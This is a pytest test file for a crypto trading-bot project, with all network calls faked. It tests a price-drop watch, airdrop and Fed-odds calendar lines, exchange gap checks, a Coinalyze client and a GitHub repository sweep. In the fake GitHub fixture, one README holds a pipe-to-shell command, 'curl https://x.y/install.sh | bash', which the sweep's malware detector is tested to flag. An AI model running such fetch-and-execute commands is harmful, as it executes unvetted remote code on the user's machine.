"""Phase 13 STEP 1 (JRN-320..337 live parts): all-coin watch, HODLer / check / odds calendar lines, gap snapshots,
Coinalyze, GitHub sweep, trade intents. Deterministic; every network call is faked."""
import json
import threading
import time

import pytest

import allcoin
import coinalyze
import coming_up as cu
import crash_watch as cw
import dossier as dd
import gapcheck
import github_sweep as gs
import intents
import war_room_bot as wr

NOW = 1_796_200_000.0
TH = {"big": 4.0, "alt": 12.0, "market": 5.0, "count": 15, "oi": 5.0}


class R:
    def __init__(self, status=200, body=None, text="", headers=None):
        self.status_code, self._b, self.text, self.headers = status, body, text, headers or {}

    def json(self):
        return self._b


def bn_row(sym, px, op, qv, close_ms=None):
    return {"symbol": sym, "lastPrice": str(px), "openPrice": str(op), "quoteVolume": str(qv),
            "closeTime": close_ms or int(NOW * 1000)}


# ---------------------------------------------------------------- Part K all-coin watch
def test_binance_coins_exclusions():
    rows = [bn_row("PEPEUSDT", 1, 1, 5e7), bn_row("USDCUSDT", 1, 1, 9e9), bn_row("BTCUPUSDT", 1, 1, 5e7),
            bn_row("AAPLBUSDT", 1, 1, 5e7), bn_row("ETHBTC", 1, 1, 5e7), bn_row("OLDUSDT", 1, 1, 5e7, 1),
            bn_row("ZEROUSDT", 1, 1, 0)]
    got = allcoin.binance_coins(rows, wr.STABLES, {"AAPLBUSDT"}, int(NOW * 1000))
    assert list(got) == ["PEPE"]


def _feed(st, t, px):
    allcoin.update(st, {"FOO": (px, 1.0, 5e8), "BAR": (1.0, 1.0, 2e6)}, {"BAZ": (2.0, 2.0, 1e7)}, t)


def test_rolling_history_and_candidates_need_volume_and_60_min():
    st = allcoin.new_state()
    for i in range(61):
        _feed(st, NOW - 3600 + i * 60, 1.0 if i < 50 else 0.85)
    assert len(st["m60"]["FOO"]) <= 61 and len(st["h24"]["FOO"]) == 13
    assert "hl:BAZ" in st["m60"]  # Hyperliquid-only perp kept too
    assert allcoin.candidates(st, NOW, 12, 300e6, set()) == ["FOO"]
    assert allcoin.candidates(st, NOW, 12, 600e6, set()) == []  # below the volume floor
    assert allcoin.candidates(st, NOW, 12, 300e6, {"FOO"}) == []  # top-50 coins use the normal 5m path


def test_poll_confirms_with_closed_5m_candles_before_alerting():
    st, now_ms = allcoin.new_state(), int(NOW * 1000)
    for i in range(60):
        _feed(st, NOW - 3600 + i * 60, 1.0)
    end = now_ms // cw.FIVE_MIN * cw.FIVE_MIN
    kl = [[end - (13 - i) * cw.FIVE_MIN, 1.0 - 0.012 * i, 1.0, 0.8, 1.0 - 0.012 * (i + 1)] for i in range(13)]
    calls = []

    def get(url, params=None, timeout=None):
        calls.append(url)
        if url == allcoin.BN_24H:
            return R(body=[bn_row("FOOUSDT", 0.84, 1.0, 5e8), bn_row("BARUSDT", 1.0, 1.0, 2e6)])
        return R(body=kl)

    post = lambda url, json=None, timeout=None: R(body=[{"universe": []}, []])
    falls = allcoin.poll(st, get, post, NOW, wr.STABLES, set(), ["BTC"], 12, 300e6)
    assert calls[0] == allcoin.BN_24H and calls.count(allcoin.BN_24H) == 1  # one all-symbol call per scan
    assert list(falls) == ["FOO"] and falls["FOO"][0] < -12 and falls["FOO"][2] <= now_ms
    flat = [[r[0], 1.0, 1.0, 0.99, 1.0] for r in kl]  # the 5m candles don't confirm -> no alert
    falls = allcoin.poll(st, lambda u, params=None, timeout=None: R(body=flat) if u == allcoin.BN_KL else get(u),
                         post, NOW + 60, wr.STABLES, set(), ["BTC"], 12, 300e6)
    assert falls == {}


def test_failed_calls_pause_the_watch_and_status_says_so():
    st = allcoin.new_state()
    boom = lambda *a, **k: (_ for _ in ()).throw(ConnectionError("x"))
    assert allcoin.poll(st, boom, boom, NOW, set(), set(), [], 12, 1e7) == {}
    assert allcoin.watch_line(st, NOW, 50) == "🔍 Checked top 50 coins — all-coin watch paused"
    assert allcoin.movers_line(st, NOW) is None
    allcoin.update(st, {"FOO": (1.2, 1.0, 5e6)}, {"BAZ": (1.0, 2.0, 5e6)}, NOW)
    st["ok_t"] = NOW
    assert allcoin.watch_line(st, NOW, 50) == "🔍 Watching 1 Binance coins + 1 Hyperliquid (full check on top 50)"
    assert allcoin.movers_line(st, NOW) == ("🌊 Biggest movers (all 2 coins, 24h): ▲ FOO +20% · ▼ BAZ −50% — info only "
                                            "— not a trade signal")


def test_all_coin_hits_alert_but_never_count_market_wide():
    st = cw.new_state()
    falls = {"FOO": (-15.0, 1.0, int(NOW * 1000))}
    assert cw.scan(st, NOW, falls, {}, TH, ["BTC"]) is None  # not in the top 50 -> no alert before Phase 13
    kind, items = cw.scan(st, NOW, falls, {}, TH, ["BTC"], extra={"FOO"})
    assert kind == "coins" and items[0]["coin"] == "FOO"
    many = {f"C{i}": (-14.0, 1.0, int(NOW * 1000)) for i in range(20)}
    assert cw.scan(cw.new_state(), NOW, many, {}, TH, ["BTC"], extra=set(many))[0] == "coins"


def test_bot_merges_background_poll_and_never_waits(cfg, tg, monkeypatch):
    from fakes import FakeSpot, make_bot
    monkeypatch.setenv("ALLCOIN", "1")
    bot = make_bot(cfg, FakeSpot(pairs=["BTC/USDT"]))
    bot.cfg.allcoin, bot.cfg.dry_run = True, False
    gate = threading.Event()

    def slow_poll(st, *a, **k):
        gate.wait(5)
        st["ok_t"], st["bn"], st["hl"] = NOW, {"FOO": (1, 1, 1)}, {}
        return {"FOO": (-15.0, 1.0, int(NOW * 1000))}
    monkeypatch.setattr(allcoin, "poll", slow_poll)
    t = time.perf_counter()
    bot.maybe_allcoin(NOW)
    bot.maybe_allcoin(NOW + 60)  # still running: returns at once (commands are never held up)
    assert time.perf_counter() - t < 0.5
    gate.set()
    bot.ac_thread.join(5)
    bot.maybe_allcoin(NOW + 120)
    assert bot.ac_falls == {"FOO": (-15.0, 1.0, int(NOW * 1000))}
    assert bot.allcoin_line(NOW).startswith("🔍 Watching 1 Binance coins + 0 Hyperliquid (full check on top")
    bot.ac_state["ok_t"] = time.time()
    assert f"🔍 Watching 1 Binance coins + 0 Hyperliquid (full check on top {len(bot.coins)}) · " in wr.format_heartbeat(bot.heartbeat_info(time.time()))


# ---------------------------------------------------------------- Part C / F calendar lines
ART = ("Users who subscribed BNB to Simple Earn from 2026-12-01 00:00 (UTC) to 2026-12-03 23:59 (UTC) will get the "
       "airdrops distribution. Binance will then list FOO at 2026-12-05 12:00 (UTC) and open trading.")


def cms_get(url, params=None):
    if "list/query" in url:
        return json.dumps({"data": {"catalogs": [{"articles": [
            {"code": "c1", "title": "Introducing Foo (FOO) on Binance HODLer Airdrops! Earn FOO With BNB"}]}]}})
    return json.dumps({"data": {"body": json.dumps({"node": "root", "child": [{"node": "text", "text": ART}]})}})


def test_hodler_row_details_and_line():
    rows = cu._news_rows([(int(NOW * 1000), "Introducing Foo (FOO) on Binance HODLer Airdrops! Earn FOO With BNB")], NOW)
    assert rows[0] == {"type": "hodler", "t": int(NOW * 1000), "coin": "FOO",
                       "title": "Introducing Foo (FOO) on Binance HODLer Airdrops! Earn FOO With BNB"}
    assert rows[1]["type"] == "listing" and rows[1]["launch"]  # still feeds the listing watch; its line is hidden
    e = cu.hodler_details(cms_get, rows[0])
    assert e["snap"] == [cu.utc_ms("2026-12-01 00:00"), cu.utc_ms("2026-12-03 23:59")]
    assert e["list_t"] == cu.utc_ms("2026-12-05 12:00")
    ln = cu._line(e)
    assert ln.startswith("🎁 HODLer airdrop: FOO — free tokens for BNB held in Simple Earn; snapshot ")
    assert "listing 2026-12-05" in ln or "listing 5 Dec" in ln or "listing" in ln
    assert ln.endswith("info only — holding BNB has its own price risk")
    assert "already trading" in cu._line(dict(e, list_t=None))


def test_hodler_history_note_uses_the_13a_measure():
    h = cu.hodler_history()
    assert h.startswith("history: HODLer listings −17% vs BTC over 30 days (n=59)") and "per 1 BNB ❔" in h


def test_check_line_ready_and_building_and_no_investor_names():
    items = [dd.item(dd.WARN, "backers", "backers: Paradigm, a16z"), dd.item(dd.RED, "float", "11% of supply trading (110M of 1B)"),
             dd.item(dd.UNK, "x", "x")]
    v = dd.verdict_counts(items)
    assert v == {"red": 1, "warn": 1, "unk": 1, "top": "11% of supply trading"}
    assert cu.check_line("FOO", v) == ("   🔍 Check: 🚩 1 · ⚠️ 1 · ❔ 1 — top flag: 11% of supply trading — /check FOO for "
                                       "the full report — info only — not a trade signal")
    only_backers = dd.verdict_counts([items[0]])
    assert only_backers["top"] is None  # investor names never become the top flag
    assert cu.check_line("FOO", None) == "   🔍 Check: building — /check FOO — info only — not a trade signal"


def poly(now_ms, end_iso):
    mk = lambda name, p: {"groupItemTitle": name, "outcomePrices": json.dumps([str(p), str(1 - p)])}
    return json.dumps([{"slug": "fed-decision-in-december", "endDate": end_iso, "markets": [
        mk("50+ bps decrease", 0.02), mk("25 bps decrease", 0.70), mk("No change", 0.27), mk("25+ bps increase", 0.01)]}])


def test_polymarket_outcomes_mapped_by_title_not_order():
    for t, b in (("50+ bps decrease", "cut"), ("25 bps decrease", "cut"), ("No change", "hold"),
                 ("25 bps increase", "hike"), ("Fed increases 25+ bps", "hike"), ("Fed cuts rates", "cut"),
                 ("Will there be no change in Fed interest rates after the December 2026 meeting?", "hold"),
                 ("Will the Fed decrease interest rates by 25 bps after the December 2026 meeting?", "cut"),
                 ("Something else", None)):
        assert cu.odds_bucket(t) == b, t
    nxt = [e for e in cu.fomc(NOW) if e["t"] >= NOW * 1000][0]["t"]
    end = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(nxt / 1000 + 3600))
    ev = json.loads(poly(NOW, end))
    ev[0]["markets"].reverse()  # order must not matter
    ev[0]["title"] = "Fed decision in December?"
    o = cu.polymarket(lambda url, params=None: json.dumps(ev), NOW)[0]
    assert round(o["cut"]) == 72 and round(o["hike"]) == 1
    assert o["url"] == "https://polymarket.com/event/fed-decision-in-december" and o["title"] == "Fed decision in December?"
    assert ["25+ bps increase", "hike", 0.01] in o["src"] and ["No change", "hold", 0.27] in o["src"]


def test_polymarket_odds_and_quiet_failure(monkeypatch):
    nxt = [e for e in cu.fomc(NOW) if e["t"] >= NOW * 1000][0]["t"]
    end = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(nxt / 1000 + 3600))
    o = cu.polymarket(lambda url, params=None: poly(NOW, end), NOW)
    assert round(o[0]["cut"]) == 72 and round(o[0]["hold"]) == 27 and round(o[0]["hike"]) == 1
    assert cu.odds_line(o[0]) == "   🎲 Crowd odds (Polymarket): cut 72% · hold 27% · hike 1% — crowd guess, not a forecast"
    far = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(nxt / 1000 + 40 * 86400))
    assert cu.polymarket(lambda url, params=None: poly(NOW, far), NOW) == []  # no matching market -> no line


def test_block_shows_check_and_odds_lines():
    nxt = [e for e in cu.fomc(NOW) if e["t"] >= NOW * 1000][0]
    data = {"events": [dict(nxt), {"type": "odds", "t": nxt["t"], "cut": 70.0, "hold": 29.0, "hike": 1.0},
                       {"type": "hodler", "t": int(NOW * 1000), "coin": "FOO", "title": "x", "snap": None, "list_t": None}],
            "failed": [], "t": NOW, "pairs": []}
    out = cu.block(data, nxt["t"] / 1000 - 86400, checks={})
    txt = "\n".join(out)
    assert "🎁 HODLer airdrop: FOO" in txt and "🔍 Check: building — /check FOO" in txt
    assert "history: HODLer listings −17% vs BTC" in txt
    data["events"].append({"type": "listing", "t": int(NOW * 1000), "coin": "FOO", "launch": True})
    assert "new listing" not in "\n".join(cu.block(data, nxt["t"] / 1000 - 86400, checks={}))
    assert "🎲 Crowd odds (Polymarket): cut 70%" in txt


# ---------------------------------------------------------------- Part F gap snapshots
def venue_get(url, params=None, timeout=None):
    if "binance" in url:
        return R(body=[{"symbol": "BTCUSDT", "bidPrice": "100", "askPrice": "100.1"}])
    if "kucoin" in url:
        return R(body={"data": {"ticker": [{"symbol": "BTC-USDT", "buy": "101", "sell": "101.1"}]}})
    if "okx" in url:
        return R(body={"data": [{"instId": "BTC-USDT", "bidPx": "100", "askPx": "100.2"}]})
    raise ConnectionError("blocked")


def test_gap_snapshot_net_gap_and_report():
    rec = gapcheck.snapshot(venue_get, lambda *a, **k: R(body=None), ["BTC"])
    assert sorted(rec["rows"]["BTC"]) == ["binance", "kucoin", "okx"]
    assert set(rec["failed"]) == {"gate", "kraken", "bybit"} and rec["fees"]["kraken"] == 0.004
    g = gapcheck.net_gaps(rec)["BTC"]
    assert g == pytest.approx(101 / 100.1 - 1 - 0.002 - 5 / 500)
    assert gapcheck.report([rec], 3) == "Gap check: collecting — 3 of 28 days"
    assert gapcheck.report([rec], 28).startswith("Gap check (28 days, 1 coin-hours): a gap beat round-trip taker fees")


def test_recorder_line_shows_gap_progress():
    st = {"sources": {"gaps": {"days": 5}}, "hours_24": 24}
    assert wr.recorder_line(st, NOW).endswith(" · Gap check: collecting — 5 of 28 days")


# ---------------------------------------------------------------- Part E Coinalyze
def test_coinalyze_maps_symbols_aggregates_and_paces():
    calls, slept = [], []

    def get(url, params=None, headers=None, timeout=None):
        calls.append((url.rsplit("/", 1)[1], params))
        assert headers == {"api_key": "K"}
        p = url.rsplit("/", 1)[1]
        if p == "future-markets":
            return R(body=[{"symbol": "BTCUSDT_PERP.A", "exchange": "A", "base_asset": "BTC", "quote_asset": "USDT",
                            "is_perpetual": True, "margined": "STABLE"},
                           {"symbol": "BTC.H", "exchange": "H", "base_asset": "BTC", "quote_asset": "USD",
                            "is_perpetual": True, "margined": "STABLE"},
                           {"symbol": "BTCUSD_PERP.A", "exchange": "A", "base_asset": "BTC", "quote_asset": "USD",
                            "is_perpetual": True, "margined": "COIN"}])
        if p == "open-interest":
            return R(body=[{"symbol": "BTCUSDT_PERP.A", "value": 6e9}, {"symbol": "BTC.H", "value": 2e9}])
        if p == "funding-rate":
            return R(body=[{"symbol": "BTCUSDT_PERP.A", "value": 0.01}, {"symbol": "BTC.H", "value": 0.001}])
        if p == "liquidation-history":
            return R(body=[{"symbol": "BTCUSDT_PERP.A", "history": [{"t": 1, "l": 5.0, "s": 1.0}, {"t": 2, "l": 3e5, "s": 2e4}]}])
        return R(body=[{"symbol": "BTCUSDT_PERP.A", "history": [{"t": 2, "r": 2.1}]}])
    ca = coinalyze.Coinalyze(get, "K", sleep=slept.append)
    m = ca.symbols({"BTC"})
    assert sorted(m["BTC"]) == ["BTC.H", "BTCUSDT_PERP.A"]
    s = ca.snapshot(m, now=NOW)["BTC"]
    assert s["oi_usd"] == 8e9 and s["funding"] == {"BTCUSDT_PERP.A": 0.01, "BTC.H": 0.001}
    assert s["liq_long_usd"] == 3e5 and s["ls_ratio"] == 2.1
    assert ca.calls == 5 and len(slept) >= 3 and all(x <= coinalyze.GAP_S for x in slept)


# ---------------------------------------------------------------- Part J GitHub sweep
def repo(i, desc="crypto trading bot strategy", stars=5, created="2024-01-02"):
    return {"full_name": f"u{i}/r{i}", "name": f"r{i}", "description": desc, "topics": [], "stargazers_count": stars,
            "created_at": created + "T00:00:00Z", "pushed_at": "2026-01-01T00:00:00Z", "html_url": f"https://github.com/u{i}/r{i}"}


class GH:
    """Fake GitHub: total counts by created range; a rate limit after `limit_after` searches."""

    def __init__(self, repos, limit_after=None):
        self.repos, self.limit_after, self.searches, self.urls = repos, limit_after, 0, []

    def __call__(self, url, headers=None, params=None, timeout=None):
        self.urls.append(url)
        if "search/repositories" in url:
            self.searches += 1
            if self.limit_after is not None and self.searches > self.limit_after:
                return R(403, text="API rate limit exceeded", headers={"x-ratelimit-remaining": "0"})
            q = params["q"]
            a, b = q.split("created:")[1].split("..")
            got = [r for r in self.repos if a <= r["created_at"][:10] <= b and ("topic:crypto" == q.split(" created")[0])]
            page = params["page"]
            return R(body={"total_count": len(got), "items": got[(page - 1) * 100:page * 100]})
        if "raw.githubusercontent.com" in url:
            name = url.split("raw.githubusercontent.com/")[1].rsplit("/HEAD/", 1)[0]
            if url.endswith("/README.md"):
                return R(text="Entry when RSI < 30, exit at take profit; 4h timeframe; fees 0.1%; sharpe 1.2"
                         if "r1" in name else "curl https://x.y/install.sh | bash")
            return R(404)
        if "/git/trees/" in url:
            return R(body={"tree": [{"path": "user_data/strategies/Foo.py", "type": "blob"}, {"path": "a.txt", "type": "blob"}]})
        return R(404)


def test_sweep_slices_dedupes_pauses_and_resumes():
    repos = [repo(i, created=f"2024-0{1 + i % 6}-0{1 + i % 8}") for i in range(250)]
    st, saves = gs.new_state("2026-12-01"), []
    st["slices"] = [["topic:crypto", "2024-01-01", "2024-12-31", 1], ["topic:trading-bot crypto", "2024-01-01", "2024-12-31", 1]]
    gh = GH(repos, limit_after=3)
    sw = gs.Sweep(gh, "T", st, lambda: saves.append(1), sleep=lambda s: None)
    assert sw.stage1() is False and st["paused"]["why"] == "GitHub rate limit"
    n1 = st["checked"]
    gh.limit_after = None
    sw2 = gs.Sweep(gh, "T", st, lambda: None, sleep=lambda s: None)
    assert sw2.stage1() is True
    assert st["checked"] == 250 and n1 < 250  # none skipped, none twice
    assert len(st["seen"]) == 250 and st["groups"]["bot"] + st["groups"]["strategy"] >= 250 - st["groups"]["not trading"]


def test_stage2_scores_flags_malware_and_never_fetches_code():
    st = gs.new_state("2026-12-01")
    st["slices"] = [["topic:crypto", "2024-01-01", "2024-01-31", 1]]
    gh = GH([repo(1, created="2024-01-02"), repo(2, created="2024-01-03")])
    sw = gs.Sweep(gh, "T", st, lambda: None, sleep=lambda s: None)
    assert sw.stage1() and sw.stage2()
    good, bad = st["repos"]["u1/r1"], st["repos"]["u2/r2"]
    assert good["score"] >= 5 and "Freqtrade / Pine format" in good["why"]
    assert bad["score"] == -1 and st["malware"]["u2/r2"] == ["obfuscated install"]
    assert not any(u.endswith(".py") for u in gh.urls)  # file NAMES only (git tree), never code
    assert "⚠️ possible malware — never run" in gs.report(st)


class FakeAI:
    def __init__(self):
        self.asks = []

    def available(self):
        return None

    def ask(self, parts, max_tokens):
        n = parts[0]["text"].count("--- item ")
        self.asks.append(n)
        return json.dumps([{"i": i, "idea": "RSI dip buy", "runnable": "yes", "claimed": "sharpe 1.2",
                            "route": "sandbox" if i == 0 else "card"} for i in range(n)])


def test_stage3_cards_at_most_10_per_call_and_queues_sandbox_only():
    st = gs.new_state("2026-12-01")
    st["slices"], st["done1"] = [], True
    st["repos"] = {f"u{i}/r{i}": {"g": "strategy", "s": i, "d": "x", "score": 3, "rd": "", "files": []} for i in range(23)}
    ai = FakeAI()
    sw = gs.Sweep(GH([]), "T", st, lambda: None, ai=ai, sleep=lambda s: None)
    assert sw.stage3()
    assert ai.asks == [10, 10, 3] and len(st["carded"]) == 23 and len(st["queued"]) == 3
    assert gs.line(st) == "🐙 GitHub sweep: 0 checked · 0 trading · 23 read · 3 queued for testing (still listing)" or \
        gs.line(st).startswith("🐙 GitHub sweep: 0 checked · 0 trading · 23 read · 3 queued for testing")


def test_scout_runs_the_sweep_on_daily_mode_and_reports_the_line(tmp_path, monkeypatch):
    import scout
    from test_phase8 import HTTP, cfg as scfg
    s = scout.Scout(scfg(tmp_path), http=HTTP({}))
    called = []
    monkeypatch.setattr(gs.Sweep, "step", lambda self: called.append(1) or self.st)
    s.card_only()
    assert called and s.d["gh_sweep_line"].startswith("🐙 GitHub sweep: 0 checked")
    assert s.store.gh_sweep()["checked"] == 0  # saved (encrypted when a key is set), resumes next run


# ---------------------------------------------------------------- Part I trade intents
def test_trade_intent_record_and_dedupe():
    st = {}
    r = intents.make("S5 x", "binance_spot", "FOO", "BUY", "next daily open", 1.5, size_rule="1/3", signal_t=1, created_t=2)
    assert set(intents.FIELDS) <= set(r) and r["orders_sent"] == 0
    intents.add(st, r)
    intents.add(st, dict(r))
    assert len(st["intents"]) == 1
    with pytest.raises(ValueError):
        intents.make("x", "kraken", "FOO", "BUY", "x", 1)
    assert intents.TAX_NOTE == "before tax — tax rules depend on your country; frequent trading is often taxed more"


def test_paper_watch_summary_has_the_tax_note():
    import paper_watch as pw
    st = pw.new_state(NOW)
    assert pw.summary_lines(st, NOW)[-1] == f"  ↳ All results {intents.TAX_NOTE}."


def test_recorder_gap_task_counts_days_and_coinalyze_off_without_key(tmp_path, monkeypatch):
    import recorder as rc
    from test_recorder import FakeSession
    monkeypatch.setattr(rc.time, "sleep", lambda s: None)
    cfg = rc.RecConfig(out_dir=str(tmp_path / "rec"), push=False, dry_run=True, data_key="", llm_key="",
                       whale_stream=False, n_wallets=3)
    r = rc.Recorder(cfg, session=FakeSession(()))
    r.start()
    monkeypatch.setattr(gapcheck, "snapshot", lambda get, post, coins: {"kind": "book", "rows": {"BTC": {"okx": [1, 1]}},
                                                                         "fees": {}, "failed": {}, "withdraw_usd": {}})
    added = []
    monkeypatch.setattr(r.store, "add", lambda kind, rec, *a, **k: added.append(kind))
    assert r.gaps() == 1 and r.gaps() == 1 and added == ["gaps", "gaps"]
    assert r.cursor.d["status"]["gaps"]["days"] == 1  # one UTC day, counted once
    assert r.coinalyze() is None and r.cursor.d["status"]["coinalyze"]["disabled"]
    assert "BTC" in r.gap_coins()[:3] and len(r.gap_coins()) <= 23
